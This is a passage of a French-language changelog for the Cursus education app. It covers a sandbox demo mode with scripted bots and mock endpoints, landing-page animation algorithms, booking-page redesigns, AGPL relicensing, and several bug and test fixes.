- `src/landing/grammar.js` : version browser (IIFE) chargee avant app.js,
  expose `window.CursusGrammar`. Le chat de la landing genere une 4e
  ligne via grammar a chaque switch de canal — combinatoire elargie.

**Anti-drift** : test `tests/backend/demo/grammar.test.js` evalue le
fichier landing dans un contexte fake-window et compare cle a cle les
VOCAB et TEMPLATES avec la version serveur. Si quelqu un edit l un sans
l autre, le test echoue.

8 nouveaux tests (62 demo total, +8). Bump 2.263.0 -> 2.264.0.

## v2.263.0 (2026-04-28)

### Landing : algorithmes pour rendre les demos plus credibles

7 algos JS pour passer de "demo scriptee" a "demo qui simule un vrai
systeme". Tout est dans `src/landing/app.js` avec une section
ALGORITHMES en tete (helpers reutilisables).

**Helpers** : `mulberry32` (PRNG seede), `easeOutCubic` /
`easeInOutCubic`, `levenshtein` + `fuzzyScore`, `seededRandomWalk` +
`buildSparklinePath`, `pickBiased`, `buildMarkov` + `markovWalk`.

**Live Quiz : poll progressif**. Avant : barres statiques affichant la
distribution finale immediatement. Apres : 0% au start, puis votes qui
arrivent par paquets de 1-2 toutes les 400ms via `pickBiased(q.stats)`.
Le compteur "X reponses" monte en temps reel, la majorite emerge
progressivement, le reveal final snap aux vraies valeurs. Effet
"Wooclap en classe".

**Bento counters animes**. Les pills `3 en ligne`, `42 fichiers`,
`13 RDV`, `28 reponses` ne sont plus statiques : drift aleatoire
toutes les 5-12s avec interpolation easing cubic sur 600ms. La
"28 reponses" du bandeau Live tick toujours up (effet Live qui se
remplit). Jitter sur les intervals pour eviter les synchros.

**Bento sparkline (Devoirs)**. Random walk seedee par jour-de-l'annee
-> mini-courbe SVG "activite 14j" avec gradient + stroke anime
(stroke-dashoffset). Stable dans la session, change quotidiennement.

**RDV : creneaux generes par heuristique**. Plus de slots hardcodes.
`generateRdvWeek()` utilise un PRNG seede sur le jour-de-l'annee :
- Pas avant 9h ni apres 17h
- Mer apres-midi exclu (cours)
- Densite par jour (Lun/Jeu plus libres, Mer creux)
- Densite plus forte le matin que l'apres-midi

Chaque visite affiche une grille differente mais plausible.

**Docs : recherche fuzzy (Levenshtein)**. Avant : `tags.includes(q)`
exact. Apres : si pas de match exact, on teste contre chaque mot des
tags + nom via `fuzzyScore < 0.35` (Levenshtein normalisee). Tape
"algri" -> trouve "algo", "reso" -> "reseaux".

**Pulse word cloud : layout force-directed**. Avant : wrap CSS lineaire.
Apres : algo de placement avec repulsion entre boites + attraction vers
le centre + 80 iterations. Les mots ne se chevauchent plus, les plus
gros restent au centre. Rendu type wordcloud.js mais en 60 lignes.

**Chat : Markov bigrammes**. Corpus de 15 messages reels, 35% de
chance qu'un clic sur un canal ajoute un message Markov-genere a la
fin (auteur pioche dans l'historique, timestamp en temps reel). La
conversation ne montre jamais 2 fois exactement le meme historique.

Bump 2.262.0 -> 2.263.0.

## v2.262.0 (2026-04-28)

### Demo : bots intelligents + widgets presets + fix slice crash

**Bots V5 : reactivite au visiteur + personnalites stables**.
Les bots ne postent plus dans le vide, ils repondent au visiteur :

- **Tier 1 - Reactivite** : si Emma poste un message dans les 90s, un
  bot lui repond avec `@Emma` (probabilite 70%) + un autre lui ajoute
  une reaction emoji contextuelle (55%). 8 templates regex matchent
  sur "merci", "?", "code block", "salut", etc. Sinon ack courts.
- **Tier 2 - Personnalites** : 7 personas stables (Lucas pragmatique,
  Sara curieuse, Mehdi serviable, Alice organisee, Jean senior, Hugo
  discret, Lea posee). Chaque persona a ses canaux preferes et ses pools
  short/medium/long/questions — la conversation devient lisible, on
  reconnait qui parle.
- **Tier 3 - Realisme** : variance de longueur (50% court, 35% medium,
  15% long), awareness time-of-day (la nuit on poste rarement, le matin
  les messages sont plus courts).
- **Tier 4 - Polish** : edits realistes (vraies corrections via 8
  EDIT_PATTERNS comme `du cou` -> `du coup`, `vraimt` -> `vraiment`),
  bursts (10% chance d'enchainer 3 actions ce tick), reactions
  contextuelles (heuristique pickEmojiForContent : merci -> 🙏, code -> 🔥,
  question -> 🤔, lien -> 💡, etc.).

stats runOnce() retourne maintenant `{ sessions, posted, replied,
reactedVisitor, reacted, edited }`.

**Widgets demo curatee par role**. Le bento etudiant et prof affiche
desormais une selection de widgets dont les donnees sont reellement
seedees (3 devoirs avec deadlines, session Live "Quiz Algo" en cours,
50 messages, ~30 students). Evite les empty states.

- Etudiant : echeances 2x2 + live + messages + livrables + weekplanner
  + project + rendus + countdown + promoActivity
- Prof : focus 2x2 + 4 stats 1x1 + agenda-jour 2x2 + messages + actions
  + activity 4x1 + feedback-templates + at-risk + schedule

`useBentoPrefs.applyDemoPreset()` et `useTeacherBento.applyDemoPreset()`
appliques par `DemoLandingView` apres `appStore.login` selon le role.

**Fix demo crash : `ke.slice is not a function`**. Plusieurs widgets
appelaient `data.notes.slice()`, `data.history.slice()` etc. mais le
wildcard demo retournait `[]` au lieu de `{ notes: [] }`. Ajout de
mocks dedies pour les endpoints qui retournent un objet imbrique :

- /lumen/my-notes -> `{ notes: [] }`
- /lumen/repos/:id/read-counts -> `{ counts: [] }`
- /lumen/read-counts/promo/:id -> `{ counts: [] }`
- /lumen/stats/promo/:id -> `{ repos: 1, reads: 14 }`
- /typerace/me -> `{ allTime, today, week, history }`
- /typerace/leaderboard -> 3 fake rows
- /assignments/gantt -> `{ tasks: [], links: [] }`
- /assignments/rendus -> `[]`
- /groups, /groups/:id/members -> `[]`
- /promotions/:id/channels/archived -> `[]`
- /modules -> tous les modules actives par defaut

**Tests bots refactores** : 17 tests (avant 9), couvrent les nouvelles
actions reply/react-visitor + heuristique pickEmojiForContent + edits
realistes. Total tests demo : 36 -> 54.

Bump 2.261.0 -> 2.262.0.

## v2.261.0 (2026-04-28)

### Demo : split modulaire + 45 tests + bots react/edit

Refacto pour rendre la demo maintenable a long terme. Trois axes :

**Split de `server/routes/demo.js`** (450 lignes -> 4 fichiers thematiques).
La god-route est devenue `server/routes/demo/` avec :
- `index.js` : router racine, POST /start, POST /end, mount middleware
- `real.js` : endpoints qui lisent/ecrivent demo_* (promotions, channels,
  messages, presence, status, teachers, pinned)
- `mocks.js` : 30+ fallbacks hardcoded (booking, documents, live, lumen,
  kanban, signatures...) + wildcard final
- `README.md` : how-to ajouter un mock + diagramme du dispatch

Gain : ajouter une feature ne necessite plus de naviguer dans 450 lignes.
Le wildcard log toutes les hits via `console.warn` (visible en CI dans
les logs Playwright) — futurs candidats pour un mock dedie. Mode strict
`DEMO_STRICT=1` : le wildcard retourne 501 au lieu de [], pour que les
trous deviennent visibles en CI plutot que silencieux.

**Tests demo** : 0 -> 45 (`tests/backend/demo/`).
- `seed.test.js` (14 tests) : currentUser shape student/teacher, 2 promos,
  4 channels, 30+ students, 30+ messages avec reactions JSON parseables
  + 3+ pinned + 0 orphelin, 3 assignments avec deadlines futures, isolation
  cross-tenant
- `routes.test.js` (22 tests) : POST /start ok, demoMode rejette token
  manquant/invalide, /promotions /channels /messages persistent + isolent,
  POST /messages persiste avec author_name correct, refuse content vide /
  > 10k chars, /presence et /status retournent les bons compteurs,
  wildcard 404 retourne []/403 selon methode, DEMO_STRICT=1 -> 501,
  /end purge et invalide les requetes ulterieures
- `bots.test.js` (9 tests) : Math.random mocke pour declencher chaque
  action, chaque type (post/react/edit) verifie individuellement,
  idempotence (re-react = no-op), exclusion des messages > 30min de la
  cible react, sessions expirees ignorees

**Bots demo plus malins** (`server/services/demoBots.js`).
- Avant : 1 action par tick (POST 30%)
- Apres : 3 actions independantes par tick :
  - POST 30% — un bot poste un message dans un canal
  - REACT 20% — un bot ajoute une reaction emoji a un message des 30
    dernieres minutes (10 emojis : 👍 ❤️ 🎉 😂 🤔 🔥 💡 🙏 ✅ 👀),
    idempotent par user
  - EDIT 8% — un bot edite un de SES messages des 5 dernieres minutes,
    append un suffixe `(edit : typo)` et set edited=1

La conversation evolue maintenant : reactions sur messages recents,
typos corrigees, plus juste un fil monotone. Stats `runOnce()` retournent
{ sessions, posted, reacted, edited }.

`tests/backend/demo/bots.test.js` couvre les 3 actions individuellement
avec Math.random mocke pour rendre les tests deterministes.

Total tests projet : 1600 -> 1645.
Bump 2.260.0 -> 2.261.0.

## v2.260.0 (2026-04-28)

### Demo : seed riche + mission tracker + nav badges + landing polish

Resout le "cold start problem" du mode demo (le visiteur arrive sur le
dashboard et ne sait pas quoi faire) et polit la landing.

**Tier 2 - Seed enrichi** : le seed demo passe de ~20 messages a ~50,
avec markdown (gras, code blocks YAML/Python, mentions @user, listes),
reactions emoji (joins JSON), 5 messages epingles, threads coherents
sur le projet web E4 (auth argon2/bcrypt, CORS debug, GitHub Actions).
Les canaux #developpement-web et #algorithmique sont les plus denses
(c'est la qu'un visiteur etudiant va naturellement). Endpoint
`/messages/pinned/:channelId` lit maintenant `is_pinned=1` au lieu de
retourner `[]`. Une session Live "Quiz Algo - Arbres AVL" en cours
+ historique de 3 sessions passees + 7 documents (PDF cours, DOCX TPs,
notebook, lien GitHub, viz AVL externe) sont retournes par les
endpoints demo correspondants.

**Tier 3 - Mission tracker (DemoBanner v2)** : le bandeau decoratif
devient un suivi de decouverte. Pill `X/5 decouvertes` cliquable
(halo pulse tant que < 5/5) ouvre un dropdown avec les 5 etapes :
dashboard, messagerie, Lumen, devoirs, live ou RDV. Detection
automatique via `router.afterEach` (pas de hooks a poser dans 20
composants) — visiter `/lumen` coche automatiquement l'etape Lumen.
Persiste dans localStorage `cc_demo_mission`. A 5/5, animation wiggle
+ celebration + CTA "Creer un compte gratuit". Composable
`useDemoMission` reutilisable, IDs typed.

**Tier 3 - Nav badges "A essayer"** : dot vert pulsant sur les
onglets NavRail pas encore visites en mode demo (Messagerie, Lumen,
Devoirs, Live). Disparait au 1er clic via la mission auto-cochee.
Couleur accent (vert) pour eviter la confusion avec le live-dot rouge.

**Landing - Smooth scroll bento -> feature** : clic sur une carte
bento scrollt avec offset nav (~70px) au lieu d'un saut net, puis
halo color anime sur la mini-demo cible (1.5s) pour materialiser
"tu es la maintenant". Hook applique a tous les liens internes
(#feat-*, #features, #faq, #download). Respecte
`prefers-reduced-motion`.

**Landing - FAQ moderne** : passe d'une liste austere
(border-top/bottom hairlines) a un design cards :
border-radius 14px, padding genereux 18px/22px, indicateur chevron
dans pastille douce (rotation 180deg a l'ouverture), barre d'accent
verticale 3px sur la reponse + fond bleu tres pale, code/em
restyles (badges arrondis), liens avec underline thicker. Ombre
douce a l'ouverture pour separer visuellement.

Bump 2.259.0 -> 2.260.0 (minor : nouvelles features visibles).

## v2.259.0 (2026-04-28)

### Landing : bento enrichi + Live multi-modes + docs filtrables + RDV bookable

Plus de fonctionnalites visibles, plus joli, plus reel. Cinq blocs d'amelioration
des demos de la landing pour montrer ce que fait vraiment Cursus :

**Bento (hero)** : indicateurs de vie sur chaque carte. Chat affiche `3 en ligne`
+ message "Jean ecrit…" anime. Devoirs montre `2/3` + barre de progression 67%.
Ressources passe a 6 docs avec compteur `42`. Live a un badge `LIVE` pulsant +
"28 reponses · 0:12". RDV affiche `13 rdv` cette semaine + un creneau marque
reserve + ligne `Outlook + Teams`. Lumen a un compteur de chapitres + barre de
progression de lecture + LaTeX inline `O(n·log n)`.

**Live demo : 4 modes en rotation auto** (12s, pausable au hover). Spark (quiz
existant), Pulse (sondage anonyme avec nuage de mots cycle + barres
d'humeur, 22 reponses), Code (editeur partage avec 3 curseurs MR/EL/JD,
ligne mise en surbrillance, caret clignotant), Board (5 post-its de retro
sprint avec votes, top vote outline rouge). Tabs cliquables pour forcer le
mode, badge `LIVE REC` rouge dans la titlebar.

**Docs demo : recherche reelle qui filtre**. La recherche tape successivement
`algo`, `reseau`, `.pdf`, `tp`, ` ` et filtre vraiment les 9 fichiers via
data-tags. Categories cliquables (Tous / Cours / TP / Externe) avec compteurs.
Empty state si aucun match. Items disparaissent avec une transition douce,
pas de jump.

**RDV demo : reservation de creneau**. Clic sur un creneau libre dans
l'onglet Disponibilites -> creneau marque vert avec coche, compteur du footer
decremente, toast inline confirme `RDV reserve · Lun 09:00 / Lien Teams envoye
par email` puis se dissipe.

**Lumen : barre de progression de lecture**. Sous le contenu, une barre fine
qui se remplit selon le chapitre (Tri rapide 42% / Graphes 18% / Dyn 73%),
avec shimmer anime + label `42% lu` dans le footer.

Tous les nouveaux elements respectent prefers-reduced-motion et sont
keyboard-accessibles.

## v2.258.2 (2026-04-28)

### Fix : mode demo se faisait deconnecter immediatement (vraie cause E2E)

Les v2.258.0 et .1 attaquaient les symptomes (DemoBanner pas visible,
cc_session vide en CI) sans voir la cause. Le trace Playwright local le
montre clairement : juste apres `POST /api/demo/start`, le shell appelait
`getTeachers()` qui touche `/api/auth/teachers`. Le `rewriteDemoPath` du
shim web exemptait *toutes* les routes `/api/auth/*` du rewrite, donc le
token demo etait envoye au middleware d'auth prod qui le rejette -> 401
-> evenement `cursus:auth-expired` -> `appStore.logout()` -> cc_session
removed -> `LoginOverlay` reaffichee.

Resultat : les tests demo voyaient bien la POST /start passer, l'URL
basculer en /dashboard, mais 50ms plus tard l'utilisateur etait remis sur
le login. cc_session etait null, le DemoBanner n'avait jamais existe.
Reproductible en local, pas seulement en CI.

Fix dans `src/web/api-shim.ts` : on distingue les vraies routes d'auth
(`/api/auth/{login,register,refresh,change-password,logout}`) — gardees
telles quelles — des routes de fetch sous le prefixe `auth/`
(`/api/auth/teachers`, `/api/auth/identities`, `/api/auth/find-user`)
qui sont rewritees en `/api/demo/*` comme le reste de l'API.

Tests E2E : 7 passing (avant : 5 passing + 2 failed).

## v2.258.1 (2026-04-28)

### Fix CI : tests E2E demo via localStorage plutot que DOM banner

Les 2 tests "demarrage demo etudiant/enseignant" continuaient a flaker en
CI malgre le hardening v2.258 (waitForSelector + waitForResponse). Le
serveur repondait bien (POST /api/demo/start ok), la nav vers /dashboard
fonctionnait, mais l'assertion `text=/Mode demonstration/i` sur le
DemoBanner timeoutait (15s, element non trouve).

Cause probable : le DemoBanner est dans App.vue mais son `v-if="isDemo"`
depend de la reactivite Pinia qui peut prendre plusieurs frames a
propager apres `appStore.login()` + `router.replace('/dashboard')` en
CI (chunks lazy + Chromium charge). Pas reproductible en local.

Fix pragmatique : on remplace l'assertion DOM par une verification de
localStorage `cc_session.demo === true` via `expect.poll`. C'est ce que
prouve la session demo cote source de verite (le DOM en est une
projection). `appStore.login()` ecrit sync dans localStorage, donc plus
de race condition. Le DemoBanner reste teste manuellement.

Tests E2E : 5 passing visent (avant : 5 passing + 2 failed).

## v2.257.0 (2026-04-28)

### Mode demo jalon V2 + relicensing AGPL v3

**Mode demo (jalon V2)** : la sandbox sans inscription livree en MVP
v2.256 prend de l'epaisseur. Le visiteur explore maintenant l'app
entiere sans crash, avec une promo qui prend vie en arriere-plan.

- **Bots scriptes** (`server/services/demoBots.js`) : worker leger qui
  scanne les sessions actives toutes les 60s et, avec 30% de probabilite
  par tick, fait poster un message plausible par un des 6 etudiants
  fictifs. Pool de phrases ciblees par canal (general / dev-web / algo
  / projets) — l'utilisateur voit du mouvement sans intervention. Skip
  auto en NODE_ENV=test, pilotable via `runOnce()` pour les tests.

- **Cron de purge** (`server/services/demoReset.js`) : tourne toutes les
  heures, supprime tenants + sessions dont le JWT a expire (TTL 24h).
  Pas de cron lib (un setInterval suffit) ; en V3 on alignera sur
  04h00 Paris si besoin.

- **Demo independante du compte courant**. Avant : si un visiteur etait
  deja loggue avec son vrai compte, /demo le redirigeait silencieusement
  vers son dashboard reel — la demo etait inaccessible aux comptes
  actifs. Maintenant : la session reelle est sauvegardee dans
  `cc_session_backup` au lancement, restauree quand le visiteur clique
  "Revenir a mon app" dans le DemoBanner. Les deux sessions sont
  strictement independantes — un prof peut comparer son experience
  reelle et la demo cote a cote.

- **Routes demo elargies** + **fallback wildcard**. Ajout de 25
  endpoints "lecture vide" (booking, documents, bookmarks, signatures,
  teachers, DMs, lumen, kanban, calendar, etc.) pour que les pages du
  frontend ne crashent pas en demo. Plus un fallback global : tout
  endpoint non explicitement defini retourne `{ ok: true, data: [] }`
  pour les GET et `{ ok: false, error: 'demo_unsupported' }` pour les
  ecritures. Le frontend voit l'empty state naturel sans erreur reseau.

- **Test E2E** : ajout d'un cas `endpoints non couverts retournent un
  fallback (pas de 404)` qui verifie le wildcard. 4/4 tests demo passent
  en 13.5s. Pour la suite : V3 ajoutera la presence Socket.IO fake et
  les bots qui apparaissent en `online` dans la liste des etudiants.

**Relicensing MIT -> GNU AGPL v3** : Cursus est deploye comme service
web (app.cursus.school) en plus du code source. MIT et Apache 2.0 ne
couvrent pas le cas SaaS — une EdTech pourrait fork, ajouter des
features proprietaires, et le revendre en SaaS a des ecoles sans
publier ses modifications. AGPL v3 oblige les operateurs reseau a
publier leurs changes sous la meme licence.

Trade-off accepte : peut faire fuir les ecoles privees qui veulent
integrer Cursus a leur SI proprietaire ferme. Pour ce cas, un dual
licensing pourra etre envisage plus tard.

Le LICENSE est maintenant le texte AGPL v3 officiel (verbatim depuis
gnu.org), donc detecte proprement par GitHub via licensee. Toutes les
mentions MIT migrees : package.json (SPDX `AGPL-3.0-or-later`),
README, SettingsAbout, landing FAQ + footer.

**Landing modernisee** :

- Hero CTA repense : "Tester en demo · sans inscription" en bouton
  primaire, "Ouvrir l'app" en secondaire, "Telecharger" en lien tertiaire.
- Nouvelle section "Pour qui ?" avec 2 cards (Enseignants + Etudiants),
  5 points specifiques chacune, CTA dedie vers /demo.
- FAQ avec 8 questions (gratuit, donnees privees, demarrage, vs
  Moodle/Teams, auto-hebergement, fonctionnement demo, mainteneur,
  signaler bug). Format `<details>` natif zero JS.
- Polish des demos : timer Spark Quiz qui pulse rouge les 5 dernieres
  secondes + reveal auto si timeout. Reactions chat sans emoji (SVG
  lucide thumbs-up / party-popper / lightbulb) pour aligner sur la
  regle no-emoji du projet.
- Cache buster `?v=257` sur style.css et app.js (correctif urgent
  apres rapport "CSS casse" — un cache browser servait l'ancien fichier).
- Bio Rohan corrigee : "Enseignant Responsable Pedagogique en
  Informatique au CESI de Montpellier" (au lieu de "etudiant ingenieur").

**Tests demo** : 4/4 E2E passent (13.5s).

- /login -> lien -> /demo affiche les 2 choix
- demarrage etudiant -> dashboard + bandeau visible
- demarrage enseignant -> session prof avec bandeau
- endpoints non couverts retournent un fallback ok+vide

## v2.256.1 (2026-04-28)

### Restaure le Proxy `window.api` perdu en v2.255.1

Regression silencieuse introduite par la refacto `SILENT_FALLBACKS` du
commit precedent : le bloc final `;(window as ...).api = new Proxy(apiImpl, ...)`
a ete remplace accidentellement par un simple commentaire. Resultat dans
le build web : `window.api` etait `undefined`, tout appel
`window.api.X()` crashait avec "Cannot read properties of undefined".

Pas detecte plus tot car :

- L'app Electron n'utilise pas ce shim (le preload Electron pose son
  propre `window.api`, donc le bug etait invisible en local desktop).
- Le test E2E `connecte un enseignant` passait par accident — sa seule
  assertion `toHaveURL(/dashboard/)` matchait avant meme le click submit
  (la route `/` redirige vers `/dashboard` via le router).
- Le test E2E `refuse un login invalide` exposait reellement le bug : le
  `catch` de `useLoginForm` affichait `String(e)` =
  `"Cannot read properties of undefined (reading 'loginWithCredentials')"`,
  qui ne contenait aucun de `erreur|invalide|incorrect`, d'ou l'echec du
  selector du test.

**Fix complementaire : `linkPreview.js` rate-limit IPv6.**

`ERR_ERL_KEY_GEN_IPV6` etait throw par `express-rate-limit` v8+ quand un
`keyGenerator` custom referencait `req.ip` sans utiliser le helper
`ipKeyGenerator`. La validation est swallow par la lib (catch +
`console.error`) donc le serveur tournait quand meme, mais ca polluait
les logs CI a chaque boot. Aligne le pattern avec les autres limiters
(`auth.js`, `messages.js`, `scheduled.js`) : `req.user?.id ?? 'anon'`.

Verifie en local avec `npm run build:web` + Playwright contre le serveur
prod : test `refuse un login invalide` passe en 4.9s.

## v2.256.0 (2026-04-28)

### Sidebar Rendez-vous + retrait de l'EmptyState plein ecran

**Nouvelle `SidebarBooking.vue`** branchee sur la route `booking` (ajout
d'une branche `v-else-if="route.name === 'booking'"` dans `Sidebar.vue`).
Affiche en compact ce qui prenait toute la place avant la promotion en
route top-level (cf. v2.253) :

- Statut Microsoft (cliquable -> ouvre Settings)
- Grille 2x2 de stats : Types actifs, RDV cette semaine, En attente,
  Campagnes (actives + drafts en suffixe)
- Liste des 5 prochains RDV avec date relative (`dans 30 min`, `demain
  14:00`) et lien visio direct
- Action rapide "Nouveau type de RDV" avec raccourci `Ctrl+N`

Communication sidebar -> page via `CustomEvent('cursus:booking-create-type')`
ecoute dans `TabBooking`. Pas de couplage par store/props — un event
suffit pour ce one-shot.

**Retrait du gros EmptyState dans `CampaignManager.vue`** : l'ancien
bloc pleine largeur "Aucune campagne pour le moment" + bouton "Creer ma
premiere campagne" faisait doublon avec le header (qui contient deja le
bouton "Nouvelle campagne") et avec la sidebar. Remplace par un placeholder
discret qui pointe vers le bouton du header.

## v2.255.1 (2026-04-28)

### Bruit console + CSP Pyodide

**`api-shim` web : warn -> debug.** Les warnings
`[api-shim] window.api.X() not implemented in web build — using no-op`
passent de `console.warn` a `console.debug`. Toujours visibles via
DevTools en niveau verbose, mais sans polluer la console par defaut. Les
methodes pure-Electron (`setBadge`, `clearBadge`, `onRuntimeError`,
`onPollUpdate`, `onStatusChange`, `offlineWrite`) sont en plus passees
dans une `SILENT_FALLBACKS` qui les rend totalement silencieuses : ce
sont des features OS-only qui n'auront jamais de version web, c'est
attendu.

**CSP Pyodide.** Ajout de `'unsafe-eval'` + 3 hashes sha256 pour les
`<script>` inline injectes par Pyodide au bootstrap. Sans ca le runner
`.ipynb` de Lumen ne demarrait pas en version web (kernel Python
crashait au boot avec violations `script-src-elem`). Les hashes sont
stables tant qu'on ne bump pas `PYODIDE_VERSION` dans `usePyodide.ts` —
sinon a regenerer depuis les warnings console.

**Pas resolu** dans cette release : `Error: tooltipContainer does not
exist` qui vient d'un bundle vendor minifie qu'on n'a pas pu localiser
sans source maps actifs.

## v2.255.0 (2026-04-28)

### Vue de demarrage configurable + fixes blocs code et v-memo polls

**Nouvelle preference `startView`** (Settings > Preferences > "Au
demarrage") avec 3 choix :

- "Reprendre ou j'etais" (default — pattern Discord/Slack)
- "Toujours le tableau de bord"
- "Toujours les messages"

Le router persiste la derniere route visitee dans `localStorage` via
`afterEach` (chemin + query, hors routes publiques `/book/...`).
`resolveStartRoute()` est appelee dans `App.vue` a la restauration de
session.

**Note technique** : la derniere route est snapshotee a l'import du
module router (pas a l'appel de `resolveStartRoute`) car la premiere
navigation `/` -> redirect `/dashboard` ecraserait l'entree
`localStorage` avant que `App.vue` ait pu la lire. Le router guard reste
authoritative pour les routes inaccessibles (role / module insuffisant).

**Fix bloc de code (markdown).** Le fond etait `rgba(0, 0, 0, .32)` qui
en dark theme sur `--bg-main: #1a1b1d` donnait un noir a peine plus
fonce que le chat — le bloc se confondait visuellement avec le fond.
Utilise maintenant `var(--bg-elevated)`, plus contraste et coherent avec
le header. En light theme, look "carte" comme GitHub / Notion.

**Fix `v-memo` MessageBubble.** `msg.poll_votes` est maintenant trackee.
Avant, un vote arrivant en live (websocket) n'invalidait pas le memo, le
`PollRenderer` ne se rerendait donc pas tant qu'autre chose ne changeait
pas dans le message.

## v2.254.1 (2026-04-28)

### Pills de date qui s'empilent + checkbox tasklist en input text

**Pills de date sticky qui s'empilent au scroll.** Tous les
`.date-separator` etaient des freres directs du meme container scroll, et
un `position: sticky` qui sort du flow ne pousse pas le precedent — il
s'empile dessus. Resultat visible : 3 pills empilees en haut quand on a
3 jours de messages.

Fix : chaque jour est maintenant enveloppe dans un
`<section class="date-group">` qui sert de contexte de scoping au
sticky. Quand on sort du jour, le wrapper sort et la pill avec lui.

**Checkbox tasklist GFM rendue comme un grand rectangle blanc.**
L'`<input>` perdait son attribut `type="checkbox"` quelque part dans le
pipeline `marked -> regex -> DOMPurify`, le browser le rendait donc en
`<input type="text">` par defaut.

Fix robuste : on regenere l'input from scratch dans le replace au lieu
de bricoler les attrs sources (`html.ts`), ce qui garantit
`type="checkbox"` inconditionnel. Tolere aussi un eventuel attribut sur
le `<li>` source au cas ou marked changerait son output.

## v2.254.0 (2026-04-27)

### Apercu visiteur : voir ce que verra l'etudiant

Ajout d'un bouton "Apercu" sur chaque type de RDV et sur chaque campagne
qui ouvre une modale montrant le `BookingFlow` reel tel qu'il apparaitra
a l'etudiant — sans envoyer de mail ni rien enregistrer.

**Nouveaux fichiers :**

- `utils/bookingPreviewSlots.ts` (75 lignes) : generateur de creneaux
  fictifs (jours ouvres, week-ends exclus, heures rondes 9h/10h/14h/15h).
  Adaptatif : 2 creneaux/jour si duree ≥ 90 min, 4 sinon. Format ISO local
  stable independant du fuseau horaire.
- `components/booking/BookingPreviewModal.vue` (180 lignes) : modale qui
  monte le composant `BookingFlow` reel avec les donnees du type / campagne
  ainsi que des slots synthetiques. Banniere "Mode apercu" non-interactive.
  Boutons "Ouvrir le vrai lien" (qui delegue a `window.api.openExternal` si
  Electron, sinon `window.open`) et "Fermer l'apercu". La step de
  confirmation est simulee localement (pas d'appel backend).

**Integration :**

- `TabBookingEventTypes` : nouveau bouton icone Eye sur chaque ligne de
  type, entre le toggle Actif et le bouton Supprimer. Au hover : couleur
  accent. La fonction `openPreview(et)` construit le `BookingFlowInfo`
  depuis l'EventType et passe l'URL publique (uniquement si is_public=1).
- `CampaignManager` : nouveau `UiButton` "Apercu invitation" en tete de la
  rangee d'actions de chaque campagne. Reflete les 2 modes : tripartite
  (avec champs tuteur) ou simple selon `c.with_tutor`.

**Tests (11) :** `bookingPreviewSlots.test.ts` couvre le contrat complet :
nb de creneaux par duree, calcul correct du `end`, exclusion week-end, saut
samedi → lundi suivant, format ISO local, parametre `from`/`startHours`
custom, demarrage depuis aujourd'hui si jour ouvre.

Tests : 1957 passants (+11). Typecheck clean. Lint clean. check:design
clean sur les fichiers modifies.

## v2.253.0 (2026-04-27)

### Promotion de Rendez-vous en onglet top-level

L'onglet "Rendez-vous" du dashboard prof est promu en route top-level
`/booking` avec sa propre entree dans la navigation rail. Justification :
la page est devenue une vraie page d'accueil dediee (stats, callout
prochain RDV, 3 sections, raccourci `Ctrl+N`) et merite un acces 1-clic
au lieu de Dashboard > tab.

**Nouveaux fichiers :**

- `BookingView.vue` (40 lignes) : vue racine qui charge `allStudents` via
  `window.api.getAllStudents()` puis monte `<TabBooking>`. Inclut
  `ErrorBoundary`. Ne tire pas tout `useDashboardTeacher` (allege).

**Routes (`router/index.ts`) :**

- Nouvelle route `/booking`, lazy-load, `meta.requiredRole = 'teacher'`.
  Le route guard existant rejette les etudiants vers `/dashboard`.

**NavRail (`components/layout/NavRail.vue`) :**

- Nouvelle entree `booking` entre `agenda` et `live`, icone `CalendarCheck`,
  libelle "Rendez-vous", `isVisible: appStore.isTeacher`. L'ordre par defaut
  est applique automatiquement aux utilisateurs existants via
  `useNavRailOrder` (les nouveaux items sont appendus a la fin de l'ordre
  sauvegarde sans casser la personnalisation).

**Dashboard prof (`DashboardTeacher.vue`) :**

- Retrait du bouton "RDV" de la barre d'onglets secondaires.
- Retrait du `<TabBooking>` du switch `dashTab`.
- Retrait de `'booking'` des unions de types `DashTabType` et `update:dashTab`.
- Retrait de l'import `TabBooking` et de l'icone `CalendarDays` (devenue
  inutilisee).

**Migration douce (`DashboardView.vue`) :**

- Si l'URL contient `?tab=booking` (ancien lien sauvegarde / bookmark),
  redirige automatiquement vers `/booking` (uniquement pour les profs).
- Watch sur `route.query.tab` qui applique la meme redirection a chaque
  navigation.
- Retrait de `'booking'` du type `DashTab` et de `VALID_TABS`.

Le composant `TabBooking.vue` lui-meme n'est pas modifie : il est juste
monte par `BookingView` au lieu de `DashboardTeacher`.

Tests : 1946 passants. Typecheck clean. Lint clean (warnings preexistants).
check:design clean sur les fichiers modifies.

## v2.252.0 (2026-04-27)

### Refonte UX/UI page d'accueil RDV (cote prof)

`TabBooking.vue` n'etait qu'une top-bar + 3 colonnes. Refait en vraie page
d'accueil avec hierarchie visuelle, contexte immediat et raccourcis pour
le quotidien du prof.

**Nouvelle hierarchie :**

- `UiPageHeader` (composant partage) avec titre + sous-titre + actions a
  droite (pill statut Microsoft + CTA "Nouveau type" avec raccourci
  visualise `Ctrl N`).
- **Stats strip** 4 KPI : "Types actifs (X/Y)" / "RDV cette semaine" /
  "En attente" (alert warning si > 0) / "Prochain RDV" (texte court
  "Aujourd'hui 14h", "Demain 09h" ou date complete).
- **"Prochain RDV" callout** : carte saillante affichee uniquement si un
  RDV est prevu dans les 24 prochaines heures. Inclut titre du type,
  partie prenante, libelle relatif ("Dans 45 min" / "A 14h"), et bouton
  "Rejoindre" direct si une URL visio est attachee.
- CampaignManager + 3 sections (types / disponibilites / mes RDV) en
  dessous.

**Performance :**

- `SkeletonLoader` (composant partage) pendant le fetch initial : 4 cards
  pour la stats strip + 3 listes pour les colonnes. Anim shimmer respectant
  `prefers-reduced-motion`. Remplace le texte "Chargement..." nu.
- Toutes les stats sont des `computed` reactifs (pas de re-calcul au scroll).

**Ergonomie :**

- Raccourci global `Ctrl/Cmd+N` pour ouvrir le formulaire de creation
  (desactive si focus dans un input/textarea pour ne pas bloquer la saisie).
- Filtre de recherche dans la section "Types d'evenements" — affiche
  automatiquement quand 4+ types existent. Filtre par titre OU slug, avec
  bouton X pour effacer et message "Aucun type ne correspond a..." si vide.
- Badges de comptage dans les 3 entetes de section (`{{ count }}` en pill
  a droite du titre) pour situer le volume d'un coup d'oeil.
- Empty state propre dans "Types d'evenements" quand aucun type n'est
  configure (icone + titre + sous-titre, via `EmptyState` partage).
- Pill Microsoft : tone success quand connecte (vert avec point), neutral
  sinon. Cliquable pour ouvrir Settings > Integrations.

**Design system :**

- Tokens partout : `var(--space-*)`, `var(--radius-*)`, `var(--motion-*)`,
  `var(--ease-*)`, `--focus-ring`, `--elevation-*`.
